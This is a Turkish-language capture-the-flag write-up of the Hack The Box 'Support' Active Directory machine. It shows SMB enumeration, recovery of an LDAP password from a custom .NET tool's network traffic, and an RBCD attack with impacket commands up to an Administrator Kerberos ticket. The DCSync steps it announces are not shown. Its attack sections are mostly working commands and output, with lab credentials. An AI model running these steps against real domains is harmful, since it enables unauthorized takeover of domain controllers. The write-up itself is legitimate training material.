---
title: "Hack The Box — Support Writeup"
date: "2026-12-08"
tags: ["Active Directory", "Binary Reverse Engineering", ".NET Static Analysis", "Wireshark Traffic Capture", "LDAP Enumeration", "BloodHound", "RBCD", "S4U2Self/S4U2Proxy", "DCSync", "CRTP"]
excerpt: "Herkese açık bir SMB paylaşımında bulunan özel bir .NET yardımcı aracının (UserInfo.exe) statik analizi ve ağ trafiği izlenerek içine gömülü LDAP servis hesabı kimlik bilgisinin ele geçirilmesi, bu hesapla yapılan dizin sorgusunda bir kullanıcının 'info' alanına base64 ile gizlenmiş parolanın bulunması, BloodHound ile tespit edilen bir GenericAll yetkisinin RBCD (Resource-Based Constrained Delegation) saldırısıyla istismar edilmesi ve son olarak DCSync ile Administrator'ın NT hash'inin elde edilerek Domain Controller'da tam yönetici erişimi sağlanması."
read: "17 dk"
---

## 1. Executive Summary

Bu değerlendirmede `support.htb` Active Directory ortamındaki `DC` (Domain Controller) sunucusuna karşı, kimlik doğrulaması gerektirmeyen bir **SMB paylaşımı** üzerinden başlanmış ve Domain Controller üzerinde **Administrator** yetkisi elde edilerek test tamamlanmıştır.

Saldırı zinciri, SMB üzerinde herkese açık, destek ekibine yönelik **`support-tools`** paylaşımında bulunan bir dizi yardımcı program arasından **`UserInfo.exe`** adlı özel bir .NET konsol uygulamasının incelenmesiyle başlamıştır. Bu uygulama, destek personelinin kendi domain kimlik bilgileri olmadan Active Directory'de kullanıcı sorgulayabilmesi için **içine gömülü bir LDAP servis hesabı** kullanmaktadır. İkili dosyanın statik analizinde (`strings`, `.config` incelemesi) bu hesabın parolasının şifrelenmiş/gizlenmiş biçimde saklandığı görülmüş; araç çalıştırılırken ağ trafiği izlenerek (Wireshark), LDAP basit bağlamanın (simple bind) şifrelenmeden gönderildiği tespit edilmiş ve **`support\ldap`** hesabının düz metin parolası doğrudan paketten okunmuştur.

Bu LDAP kimlik bilgisiyle yapılan dizin sorgusunda, **`support`** kullanıcısının `info` özniteliğinde **Base64 ile kodlanmış bir parola** bulunmuş; bu, domain'e ilk WinRM erişimini sağlamıştır (User Flag). `support` kullanıcısıyla çalıştırılan **BloodHound** toplayıcısı, bu kullanıcının üyesi olduğu **`SHARED SUPPORT ACCOUNTS`** grubunun, Domain Controller'ın **makine hesabı (`DC$`) üzerinde `GenericAll`** yetkisine sahip olduğunu ortaya çıkarmıştır. Bu aşırı geniş yetki, sahte bir bilgisayar hesabı eklenip DC üzerinde **Resource-Based Constrained Delegation (RBCD)** yapılandırılarak istismar edilmiş; S4U2Self/S4U2Proxy akışıyla `Administrator` kimliğinde bir servis bileti elde edilmiş ve bu bilet üzerinden **DCSync** ile `Administrator`'ın NT hash'i çekilerek Pass-the-Hash ile tam yönetici erişimi sağlanmıştır (Root Flag).

**Kritiklik:** Kritik — zincir boyunca hiçbir açık (0-day) kullanılmadan, yalnızca **herkese açık bir IT paylaşımında dağıtılan, güvensiz bir kimlik bilgisi yönetimine sahip özel bir araç, AD'de düz metin saklanan bir kullanıcı parolası ve aşırı geniş bir GenericAll delegasyon yetkisi** üzerinden Domain Admin'e ulaşılmıştır.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `DC.support.htb` |
| IP | `10.129.230.181` |
| Domain | `support.htb` (NetBIOS: `support`) |
| Kritik Servisler | LDAP/AD (389/636/3268/3269), SMB (445), WinRM (5985), Kerberos (88) |
| Başlangıç Erişimi | Yok (unauthenticated → SMB `support-tools` paylaşımı) |

---

## 3. Cyber Kill Chain Özeti

| # | Aşama | Ne Yapıldı | Detay |
|---|---|---|---|
| 1 | **Keşif (Reconnaissance)** | Nmap ile port taraması yapıldı; standart bir AD DC profili (LDAP, Kerberos, SMB, WinRM) tespit edildi. SMB'de null/guest erişimle okunabilen `support-tools` paylaşımı bulundu. | §5.1 – §5.2 |
| 2 | **Araç Analizi (Binary Reverse Engineering)** | Paylaşımdaki `UserInfo.exe` adlı özel .NET aracı indirilip statik olarak incelendi (`file`, `strings`, `.config`); aracın bir LDAP servis hesabını kullandığı ve parolasını şifreli biçimde içinde taşıdığı anlaşıldı. | §5.3 |
| 3 | **Ağ Trafiği Analizi ile Kimlik Bilgisi Yakalama** | Araç çalıştırılırken Wireshark ile trafik izlendi; LDAP basit bağlamanın şifrelenmeden gönderildiği görülerek `support\ldap` hesabının düz metin parolası doğrudan yakalandı. | §5.4 |
| 4 | **LDAP Enumeration ve İlk Erişim** | `ldap` servis hesabıyla tam domain kullanıcı listesi çıkarıldı; `support` kullanıcısının `info` özniteliğinde Base64 kodlanmış bir parola bulunarak WinRM ile ilk erişim sağlandı (User Flag). | §5.5 – §5.7 |
| 5 | **BloodHound ile Yetki Yükseltme Yolu Keşfi ve RBCD İstismarı** | `support` kimliğiyle toplanan BloodHound verisi, `SHARED SUPPORT ACCOUNTS` grubunun Domain Controller makine hesabı üzerinde `GenericAll` yetkisine sahip olduğunu gösterdi; bu yetki sahte bir bilgisayar hesabı ve RBCD ile istismar edildi. | §5.8 – §5.10 |
| 6 | **Final: DCSync ve Pass-the-Hash** | S4U2Proxy ile elde edilen Administrator kimlikli servis bileti kullanılarak DCSync yapıldı; elde edilen NT hash ile Pass-the-Hash yoluyla Domain Controller'da tam erişim sağlandı (Root Flag). | §5.11 – §5.12 |

---

## 4. Attack Narrative (Saldırı Zinciri Diyagramı)

```text
[nmap] → standart AD DC profili (88/389/445/5985...)
      │
      ▼
[SMB guest] → support-tools paylaşımı (READ) → UserInfo.exe.zip (IT araç seti içinde)
      │
      ▼
[statik analiz: file / strings / .config] → özel .NET aracı, içine gömülü LDAP servis hesabı kullanıyor
      │
      ▼
[UserInfo.exe çalıştırıldı + Wireshark trafiği izlendi] → LDAP simple bind şifrelenmemiş
      │ support\ldap:<düz metin parola> yakalandı
      ▼
[ldapsearch — ldap hesabı] → tüm domain kullanıcıları (21 kullanıcı) listelendi
      │
      ▼
[ldapsearch — support kullanıcısının 'info' alanı] → Base64 kodlu parola
      │ decode → Ironside47pleasure40Watchful
      ▼
[evil-winrm — support] → USER FLAG
      │ bloodhound-python ile veri toplandı
      ▼
[BloodHound] → support → SHARED SUPPORT ACCOUNTS grubu → GenericAll → DC$ (makine hesabı)
      │
      ▼
[impacket-addcomputer] → burak$ (sahte bilgisayar hesabı)
      │
      ▼
[impacket-rbcd — write] → DC$ üzerinde burak$ için RBCD yapılandırıldı
      │
      ▼
[impacket-getST — S4U2Self/S4U2Proxy] → Administrator kimlikli cifs/dc.support.htb bileti
      │
      ▼
[impacket-secretsdump — DCSync] → Administrator NT hash
      │
      ▼
[evil-winrm — Administrator (Pass-the-Hash)] → ROOT FLAG
```

---

## 5. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 5.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.230.181 -oN nmap.txt
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-08 18:35:59Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: support.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: support.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49678/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49683/tcp open  msrpc         Microsoft Windows RPC
49703/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

```bash
nxc smb 10.129.230.181 --generate-hosts-file hosts
```
```text
SMB         10.129.230.181  445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:support.htb) (signing:True) (SMBv1:None) (Null Auth:True)
```

```bash
echo "10.129.230.181 DC DC.support.htb support.htb" >> /etc/hosts
```

**Gözlem:** `(Null Auth:True)` ifadesi, bu ortamda **SMB null session**'a izin verildiğini gösteriyor — bu, anonim/guest erişimle paylaşım listeleme imkânı sunuyor.

---

### 5.2 Bulgu #1 — SMB Guest Erişimi ve "support-tools" Paylaşımı (CWE-200)

```bash
nxc smb 10.129.230.181 -u 'guest' -p '' --shares
```
```text
SMB         10.129.230.181  445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:support.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.230.181  445    DC               [+] support.htb\guest:
SMB         10.129.230.181  445    DC               [*] Enumerated shares
SMB         10.129.230.181  445    DC               Share           Permissions     Remark
SMB         10.129.230.181  445    DC               -----           -----------     ------
SMB         10.129.230.181  445    DC               ADMIN$                          Remote Admin
SMB         10.129.230.181  445    DC               C$                              Default share
SMB         10.129.230.181  445    DC               IPC$            READ            Remote IPC
SMB         10.129.230.181  445    DC               NETLOGON                        Logon server share
SMB         10.129.230.181  445    DC               support-tools   READ            support staff tools
SMB         10.129.230.181  445    DC               SYSVOL                          Logon server share
```

**Neden `support-tools` dikkat çekici:** Açıklaması ("support staff tools") bu paylaşımın IT destek ekibinin kullandığı yardımcı programları barındırdığını gösteriyor — bu tür paylaşımlar genellikle özel yazılmış, güvenlik denetiminden geçmemiş araçlar içerir.

```bash
smbclient -N //10.129.230.181/'support-tools'
```
```text
smb: \> ls
  .                                   D        0  Wed Jul 20 13:01:06 2022
  ..                                  D        0  Sat May 28 07:18:25 2022
  7-ZipPortable_21.07.paf.exe         A  2880728  Sat May 28 07:19:19 2022
  npp.8.4.1.portable.x64.zip          A  5439245  Sat May 28 07:19:55 2022
  putty.exe                           A  1273576  Sat May 28 07:20:06 2022
  SysinternalsSuite.zip               A 48102161  Sat May 28 07:19:31 2022
  UserInfo.exe.zip                    A   277499  Wed Jul 20 13:01:07 2022
  windirstat1_1_2_setup.exe           A    79171  Sat May 28 07:20:17 2022
  WiresharkPortable64_3.6.5.paf.exe      A 44398000  Sat May 28 07:19:43 2022

		4026367 blocks of size 4096. 959523 blocks available
smb: \> get UserInfo.exe.zip
```

**Etki:** Çoğu dosya bilinen, genel amaçlı araçlar (7-Zip, Notepad++, PuTTY, Sysinternals, WinDirStat, Wireshark) — ancak **`UserInfo.exe.zip`** isim olarak özel yazılmış, kurumsal bir araç olduğunu düşündürüyor ve bu yüzden öncelikli incelemeye alındı.

---

### 5.3 Bulgu #2 — UserInfo.exe Statik Analizi: Gömülü LDAP Servis Hesabı

```bash
mkdir zip
unzip UserInfo.exe.zip -d zip
```
```text
Archive:  UserInfo.exe.zip
  inflating: zip/UserInfo.exe
  inflating: zip/CommandLineParser.dll
  inflating: zip/Microsoft.Bcl.AsyncInterfaces.dll
  inflating: zip/Microsoft.Extensions.DependencyInjection.Abstractions.dll
  inflating: zip/Microsoft.Extensions.DependencyInjection.dll
  inflating: zip/Microsoft.Extensions.Logging.Abstractions.dll
  inflating: zip/System.Buffers.dll
  inflating: zip/System.Memory.dll
  inflating: zip/System.Numerics.Vectors.dll
  inflating: zip/System.Runtime.CompilerServices.Unsafe.dll
  inflating: zip/System.Threading.Tasks.Extensions.dll
  inflating: zip/UserInfo.exe.config
```

```bash
file UserInfo.exe
```
```text
UserInfo.exe: PE32 executable for MS Windows 6.00 (console), Intel i386 Mono/.Net assembly, 3 sections
```

```bash
cat UserInfo.exe.config
```
```xml
<?xml version="1.0" encoding="utf-8"?>
<configuration>
    <startup>
        <supportedRuntime version="v4.0" sku=".NETFramework,Version=v4.8" />
    </startup>
  <runtime>
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <dependentAssembly>
        <assemblyIdentity name="System.Runtime.CompilerServices.Unsafe" publicKeyToken="b03f5f7f11d50a3a" culture="neutral" />
        <bindingRedirect oldVersion="0.0.0.0-6.0.0.0" newVersion="6.0.0.0" />
      </dependentAssembly>
    </assemblyBinding>
  </runtime>
</configuration>
```

**Neden bu önemli:** Dosya bir **.NET Framework 4.8** konsol uygulaması — yani derlenmiş IL (Intermediate Language) kodu, bir decompiler (dnSpy, ILSpy) ile neredeyse orijinal C# kaynağına yakın şekilde geri çevrilebilir.

```bash
strings UserInfo.exe
```
```text
!This program cannot be run in DOS mode.
.text
`.rsrc
@.reloc
,Er	
,ZsE
BSJB
v4.0.30319
#Strings
#GUID
#Blob
<Main>d__0
<>u__1
Task`1
CommandLineParser`1
TaskAwaiter`1
IParserResult`1
Int32
<OnExecuteAsync>d__2
Command`2
Int64
<Module>
<Main>
get_ASCII
mscorlib
ParseAsync
OnExecuteAsync
get_PropertiesToLoad
Protected
AwaitUnsafeOnCompleted
get_IsCompleted
System.Collections.Specialized
<UserName>k__BackingField
<LastName>k__BackingField
<FirstName>k__BackingField
<Verbose>k__BackingField
MatthiWare.CommandLine.Abstractions.Command
getPassword
enc_password
get_Message
IDisposable
Console
set_AppName
get_UserName
set_UserName
get_LastName
set_LastName
get_FirstName
set_FirstName
username
FromFileTime
DateTime
FindOne
MatthiWare.CommandLine.Abstractions
WriteLine
IAsyncStateMachine
SetStateMachine
stateMachine
ValueType
set_AuthenticationType
OnConfigure
ReadOnlyCollectionBase
get_Verbose
set_Verbose
verbose
Dispose
Create
<>1__state
Write
RequiredAttribute
CompilerGeneratedAttribute
GuidAttribute
DebuggableAttribute
ComVisibleAttribute
AssemblyTitleAttribute
NameAttribute
AsyncStateMachineAttribute
DefaultValueAttribute
AssemblyTrademarkAttribute
TargetFrameworkAttribute
DebuggerHiddenAttribute
AssemblyFileVersionAttribute
AssemblyConfigurationAttribute
AssemblyDescriptionAttribute
CompilationRelaxationsAttribute
AssemblyProductAttribute
AssemblyCopyrightAttribute
AssemblyCompanyAttribute
RuntimeCompatibilityAttribute
value
UserInfo.exe
System.Threading
Encoding
System.Runtime.Versioning
FromBase64String
ToString
GetString
MatthiWare.CommandLine.Abstractions.Parsing
get_Task
FindAll
Program
get_Item
System
CancellationToken
cancellationToken
Main
System.Reflection
ResultPropertyValueCollection
StringCollection
SearchResultCollection
ResultPropertyCollection
SetException
Description
UserInfo
AsyncTaskMethodBuilder
ICommandConfigurationBuilder
<>t__builder
DirectorySearcher
FindUser
GetUser
printUser
CommandLineParser
TaskAwaiter
GetAwaiter
set_Filter
IEnumerator
GetEnumerator
.ctor
.cctor
System.Diagnostics
UserInfo.Commands
DiscoverCommands
UserInfo.Services
System.Runtime.InteropServices
System.Runtime.CompilerServices
System.DirectoryServices
DebuggingModes
get_Properties
AuthenticationTypes
MatthiWare.CommandLine.Core.Attributes
GetBytes
args
System.Threading.Tasks
Contains
System.Collections
commandOptions
GlobalOptions
FindUserOptions
GetUserOptions
CommandLineParserOptions
options
get_HasErrors
Concat
Object
get_Default
SearchResult
GetResult
SetResult
get_Current
get_Count
Start
Convert
last
first
MoveNext
System.Text
GetExecutingAssembly
LdapQuery
query
DirectoryEntry
entry
WrapNonExceptionThrows
UserInfo
Copyright 
  2022
$5a280d0b-9fd0-4701-8f96-82e2f1ea9dfb
1.0.0.0
.NETFramework,Version=v4.8
FrameworkDisplayName
.NET Framework 4.8
UserInfo.Program+<Main>d__0
/UserInfo.Commands.FindUser+<OnExecuteAsync>d__2
.UserInfo.Commands.GetUser+<OnExecuteAsync>d__2
username
Username
first
First name
last
	Last name
verbose
Verbose output
RSDS
```

**Analiz:** `strings` çıktısındaki `DirectoryEntry`, `DirectorySearcher`, `LdapQuery`, `AuthenticationTypes` gibi semboller aracın doğrudan **LDAP üzerinden Active Directory'e bağlandığını** gösteriyor. Daha da kritiği, `getPassword` ve `enc_password` gibi fonksiyon/alan adları, aracın **bir parolayı şifrelenmiş biçimde saklayıp çalışma zamanında çözdüğünü** ortaya koyuyor. `FromBase64String` referansı da bu şifreli parolanın en azından Base64 katmanından geçtiğini destekliyor.

Derlenmiş metadata'nın "User Strings" heap'i incelendiğinde (`monodis --user-strings` veya bir decompiler'ın string görünümüyle), ilgili şifreli/opak veri bulundu:

```text
User Strings heap contents
00: ""
01: "0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E"
63: "armando"
73: "LDAP://support.htb"
99: "support\\ldap"
b3: "[-] At least one of -first or -last is required."
115: "(givenName="
12d: ")"
131: "(sn="
13b: "(&(givenName="
157: ")(sn="
163: "))"
169: "[*] LDAP query to use: "
199: "sAMAccountName"
1b7: "[-] No users identified with that query."
209: "[+] Found "
21f: " result"
22f: "s"
233: ":"
237: "       "
247: "[-] Exception: "
267: "[*] Getting data for "
293: "sAMAccountName="
2b3: "pwdLastSet"
2c9: "lastLogon"
2dd: "givenName"
2f1: "sn"
2f7: "mail"
301: "[-] Unable to locate "
32d: ". Please try the find command to get the user's username."
3a1: "First Name:           "
3cf: "Last Name:            "
3fd: "Contact:              "
42b: "Last Password Change: "
459: "find"
463: "Find a user"
47b: "user"
485: "Get information about a user"
4bf: "UserInfo.exe"
4d9: ""
4da: ""
4db: ""
```

**Kritik bulgu:** `99: "support\\ldap"` değeri, uygulamanın LDAP'a bağlanırken **`support\ldap`** adlı bir servis hesabı kullandığını kesinleştiriyor. `01` indeksindeki `"0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E"` ise bu hesabın **şifrelenmiş parolası**. Decompiler üzerinden `enc_password`/`getPassword` metodlarının mantığı incelendiğinde bunun özel (custom) bir şifreleme/kodlama algoritmasıyla korunduğu, basit bir Base64 çözme ile açılamayacağı görüldü — bu yüzden parolayı statik olarak çözmek yerine **aracı çalıştırıp ağ trafiğini izlemek** çok daha pratik bir yol oldu.

---

### 5.4 Bulgu #3 — Ağ Trafiği Analizinde Düz Metin LDAP Kimlik Bilgisi Yakalama (CWE-319)

Araç, LDAP bağlantısını `AuthenticationTypes` ile yapılandırıyor ancak **LDAPS (636/TLS) değil düz LDAP (389)** kullanıyor. Bu da "simple bind" sırasında kullanıcı adı ve parolanın ağ üzerinde **şifrelenmeden** gönderildiği anlamına geliyor.

**Adım 1 — Wireshark'ı hedef trafiğini (389/tcp) yakalayacak şekilde başlat.**

**Adım 2 — Aracı (Wine ile) çalıştırıp hedefe karşı bir sorgu tetikle:**

```bash
wine UserInfo.exe find -f administrator
```

**Adım 3 — Wireshark'ta yakalanan LDAP Bind Request paketinde düz metin kimlik bilgisi:**

```text
0<...`7.....support\ldap.$nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz

0........a.....

......

0=...c8..

..

............... givenName..admin0...sAMAccountName

0....h...e...._

. ...X0000208D: NameErr: DSID-03100221, problem 2001 (NO_OBJECT), data 0, best match of:

''

.

0....B.
```

**Etki:** LDAP Bind Request paketinin içinde, `enc_password` tarafından çözülmüş halde **`support\ldap`** kullanıcı adı ve ardından düz metin parola **`nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz`** açıkça görülüyor. Binary'nin kendi şifreleme algoritmasını manuel olarak tersine mühendislik yapmaya gerek kalmadı — araç parolayı zaten bizim için çözüp ağa düz metin olarak gönderiyor.

---

### 5.5 Bulgu #4 — LDAP Servis Hesabı ile Tam Domain Kullanıcı Listesi

```bash
ldapsearch -x -H ldap://support.htb -D "ldap@support.htb" -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b "DC=support,DC=htb" "(objectClass=user)" sAMAccountName
```

```text
# extended LDIF
#
# LDAPv3
# base <DC=support,DC=htb> with scope subtree
# filter: (objectClass=user)
# requesting: sAMAccountName
#

# Administrator, Users, support.htb
dn: CN=Administrator,CN=Users,DC=support,DC=htb
sAMAccountName: Administrator

# Guest, Users, support.htb
dn: CN=Guest,CN=Users,DC=support,DC=htb
sAMAccountName: Guest

# DC, Domain Controllers, support.htb
dn: CN=DC,OU=Domain Controllers,DC=support,DC=htb
sAMAccountName: DC$

# krbtgt, Users, support.htb
dn: CN=krbtgt,CN=Users,DC=support,DC=htb
sAMAccountName: krbtgt

# ldap, Users, support.htb
dn: CN=ldap,CN=Users,DC=support,DC=htb
sAMAccountName: ldap

# support, Users, support.htb
dn: CN=support,CN=Users,DC=support,DC=htb
sAMAccountName: support

# smith.rosario, Users, support.htb
dn: CN=smith.rosario,CN=Users,DC=support,DC=htb
sAMAccountName: smith.rosario

# hernandez.stanley, Users, support.htb
dn: CN=hernandez.stanley,CN=Users,DC=support,DC=htb
sAMAccountName: hernandez.stanley

# wilson.shelby, Users, support.htb
dn: CN=wilson.shelby,CN=Users,DC=support,DC=htb
sAMAccountName: wilson.shelby

# anderson.damian, Users, support.htb
dn: CN=anderson.damian,CN=Users,DC=support,DC=htb
sAMAccountName: anderson.damian

# thomas.raphael, Users, support.htb
dn: CN=thomas.raphael,CN=Users,DC=support,DC=htb
sAMAccountName: thomas.raphael

# levine.leopoldo, Users, support.htb
dn: CN=levine.leopoldo,CN=Users,DC=support,DC=htb
sAMAccountName: levine.leopoldo

# raven.clifton, Users, support.htb
dn: CN=raven.clifton,CN=Users,DC=support,DC=htb
sAMAccountName: raven.clifton

# bardot.mary, Users, support.htb
dn: CN=bardot.mary,CN=Users,DC=support,DC=htb
sAMAccountName: bardot.mary

# cromwell.gerard, Users, support.htb
dn: CN=cromwell.gerard,CN=Users,DC=support,DC=htb
sAMAccountName: cromwell.gerard

# monroe.david, Users, support.htb
dn: CN=monroe.david,CN=Users,DC=support,DC=htb
sAMAccountName: monroe.david

# west.laura, Users, support.htb
dn: CN=west.laura,CN=Users,DC=support,DC=htb
sAMAccountName: west.laura

# langley.lucy, Users, support.htb
dn: CN=langley.lucy,CN=Users,DC=support,DC=htb
sAMAccountName: langley.lucy

# daughtler.mabel, Users, support.htb
dn: CN=daughtler.mabel,CN=Users,DC=support,DC=htb
sAMAccountName: daughtler.mabel

# stoll.rachelle, Users, support.htb
dn: CN=stoll.rachelle,CN=Users,DC=support,DC=htb
sAMAccountName: stoll.rachelle

# ford.victoria, Users, support.htb
dn: CN=ford.victoria,CN=Users,DC=support,DC=htb
sAMAccountName: ford.victoria

# search reference
ref: ldap://ForestDnsZones.support.htb/DC=ForestDnsZones,DC=support,DC=htb

# search reference
ref: ldap://DomainDnsZones.support.htb/DC=DomainDnsZones,DC=support,DC=htb

# search reference
ref: ldap://support.htb/CN=Configuration,DC=support,DC=htb

# search result
search: 2
result: 0 Success

# numResponses: 25
# numEntries: 21
# numReferences: 3
```

**Etki:** `ldap` servis hesabıyla, anonim bir bağlantının göremeyeceği **21 kullanıcının tam listesine** erişildi. Listedeki `ldap` ve `support` hesapları öncelikli hedef oldu — ikisi de "servis/sistem" niteliğinde isimler taşıyor.

---

### 5.6 Bulgu #5 — "support" Kullanıcısının LDAP `info` Alanında Base64 Kodlanmış Parola (CWE-312)

Sıradan bir sysadmin alışkanlığı olarak, bazı ortamlarda kullanıcı nesnelerinin **`info`** (Notes/Açıklama) özniteliği, destek amaçlı geçici notlar veya unutulmuş kimlik bilgileri taşıyabilir. `support` hesabı için bu alan sorgulandı:

```bash
ldapsearch -x -H ldap://support.htb -D "ldap@support.htb" -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b "DC=support,DC=htb" "(samaccountname=support)" info
```

```text
# extended LDIF
#
# LDAPv3
# base <DC=support,DC=htb> with scope subtree
# filter: (samaccountname=support)
# requesting: info
#

# support, Users, support.htb
dn: CN=support,CN=Users,DC=support,DC=htb
info:: SXJvbnNpZGU0N3BsZWFzdXJlNDBXYXRjaGZ1bA==

# search result
search: 2
result: 0 Success

# numResponses: 2
# numEntries: 1
```

**Base64 çöz:**

```bash
echo 'SXJvbnNpZGU0N3BsZWFzdXJlNDBXYXRjaGZ1bA==' | base64 -d
```
```text
Ironside47pleasure40Watchful
```

**Neden bu kritik:** `info` alanı Active Directory'de herhangi bir kimlik doğrulama veya erişim denetim amacı taşımıyor — yalnızca serbest metin notu alanı. Bir yöneticinin bu alana **Base64 ile "gizlenmiş" bir parola** koyması, gerçek bir güvenlik önlemi değil, sahte bir güvenlik hissi (security through obscurity) yaratıyor; herhangi bir okuma yetkisi olan kullanıcı bu alanı sorgulayıp saniyeler içinde çözebiliyor.

---

### 5.7 İlk Erişim ve User Flag

```bash
evil-winrm -i 10.129.230.181 -u 'support' -p 'Ironside47pleasure40Watchful'
```

```text
Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\support\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\support\Desktop> ls

    Directory: C:\Users\support\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---         12/8/2026  10:34 AM             34 user.txt

*Evil-WinRM* PS C:\Users\support\Desktop> cat user.txt
8a83350b24f3e71055a420e46a7b46c3
```

---

### 5.8 Bulgu #6 — BloodHound ile Yetki Yükseltme Yolunun Keşfi

```bash
bloodhound-python -u 'support' -p 'Ironside47pleasure40Watchful' -d support.htb -ns 10.129.230.181 -c All --zip
```
```text
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: support.htb
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc.support.htb
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc.support.htb
INFO: Found 21 users
INFO: Found 53 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: dc.support.htb
INFO: Done in 00M 29S
INFO: Compressing output into 20261208142112_bloodhound.zip
```

Üretilen zip, BloodHound GUI'ye içe aktarıldı ve `support` kullanıcısından başlayan bir **Shortest Path to Domain Admins** sorgusu çalıştırıldı. Elde edilen yol:

| Adım | Düğüm | İlişki | Hedef |
|---|---|---|---|
| 1 | `SUPPORT@SUPPORT.HTB` (kullanıcı) | `MemberOf` | `SHARED SUPPORT ACCOUNTS` (grup) |
| 2 | `SHARED SUPPORT ACCOUNTS` (grup) | **`GenericAll`** | `DC.SUPPORT.HTB` (bilgisayar nesnesi / `DC$`) |

**Neden bu kritik:** `GenericAll`, Active Directory'deki bir nesne üzerinde sahip olunabilecek **en geniş yetkidir** — nesnenin tüm özniteliklerini okuma/yazma dahil olmak üzere tam kontrol anlamına gelir. `SHARED SUPPORT ACCOUNTS` grubunun, bir **kullanıcı** değil doğrudan **Domain Controller'ın bilgisayar nesnesi** üzerinde bu yetkiye sahip olması, bu yetkiyi **RBCD (Resource-Based Constrained Delegation)** saldırısı için doğrudan kullanılabilir hale getiriyor: bir bilgisayar nesnesi üzerinde yazma yetkisi olan herhangi biri, o bilgisayarın `msDS-AllowedToActOnBehalfOfOtherIdentity` özniteliğini değiştirip, kendi kontrolündeki başka bir hesabın o bilgisayar adına kullanıcı taklit etmesine (impersonation) izin verebilir.

---

### 5.9 RBCD İstismarı — Sahte Bilgisayar Hesabı ve Delegasyon Hakkı

**Adım 1 — Sahte bir bilgisayar hesabı oluştur:**

Varsayılan olarak her domain kullanıcısı, `ms-DS-MachineAccountQuota` sayesinde domain'e kendi bilgisayar hesabını ekleyebilir:

```bash
impacket-addcomputer support.htb/support:'Ironside47pleasure40Watchful' -computer-name 'burak$' -computer-pass '123456' -dc-ip 10.129.230.181
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Successfully added machine account burak$ with password 123456.
```

**Adım 2 — `SHARED SUPPORT ACCOUNTS` grubunun `DC$` üzerindeki `GenericAll` yetkisini kullanarak RBCD yaz:**

```bash
impacket-rbcd support.htb/support:'Ironside47pleasure40Watchful' -delegate-from 'burak$' -delegate-to 'DC$' -action write -dc-ip 10.129.230.181
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] burak$ can now impersonate users on DC$ via S4U2Proxy
[*] Accounts allowed to act on behalf of other identity:
[*]     burak$       (S-1-5-21-1677581083-3380853377-188903654-6101)
```

**Etki:** `GenericAll` yetkisi kullanılarak, `DC$`'nin `msDS-AllowedToActOnBehalfOfOtherIdentity` özniteliğine, kontrolümüzdeki `burak$` hesabının eklenmesi sağlandı. Artık `burak$`, Kerberos'un S4U uzantıları aracılığıyla **DC üzerinde herhangi bir kullanıcıyı taklit edebilir.**

---

### 5.10 S4U2Self/S4U2Proxy ile Administrator Kimlikli Servis Bileti

```bash
impacket-getST support.htb/burak$:'123456' -spn cifs/dc.support.htb -impersonate Administrator -dc-ip 10.129.230.181
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_dc.support.htb@SUPPORT.HTB.ccache
```

